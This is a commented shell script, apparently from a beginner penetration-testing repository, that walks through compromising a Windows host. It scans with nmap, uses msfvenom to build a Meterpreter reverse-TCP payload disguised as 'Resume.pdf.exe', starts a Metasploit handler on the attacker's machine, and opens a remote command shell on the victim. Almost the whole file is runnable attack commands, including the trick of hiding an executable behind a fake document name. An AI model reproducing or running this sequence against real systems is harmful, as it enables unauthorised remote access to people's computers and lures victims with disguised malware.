<<COMMENT

    It contains the testing scripts or step-by-step scripts for guiding different testing and attacking scenerios !

    Tools, we used here :
    1. nmap : for scanning the network, before we start the attack. Also for getting the data related to open ports available over to that network.
    2. msfvenom : It is used for generating the malware file for running and accessing the shell via the tcp port from linux terminal.
    3. msfconsole : It is used for running the attack or exploiting the windows machine together by accessing the shell or terminal through metasploitable.

COMMENT

# checking commands before testing the network
nmap -h

# running the test or network scanning
nmap -A windows_ip -Pn                                          # will show the open ports that are running

# checking the details of msfvenom
msfvenom

# getting the details of the payloads before using it
msfvenom -l payloads

# generating the malware file before using it
msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=linux_ip lport=4444 -f exe -o Resume.pdf.exe

file Resume.pdf.exe                                             # checking the files details

# using msfconsole for testing & running the files
msfconsole

# inisde msfconsole
use exploit/multi/handler                                       # specific directory for getting related files before running the exploit

options                                                         # checking the port and ip of the exploit

set payload windows/x64/meterpreter/reverse_tcp                 # setting the payload before using it for exploitations

set lhost linux_ip                                              # setting ip address before running the exploit

options                                                         # checking the options of exploit as a confirmation check

# running the exploit and when it will work, it will show the warning message
exploit

# it will show meterpreter when the connections get established successfully
help                                                            # checking the commands if it works

shell                                                           # starting the cmd or command prompt

# it will open the cmd at that particular folder where our malware file is stored
net user                                                        # checking the cmd if runs properly by testing the commands of windows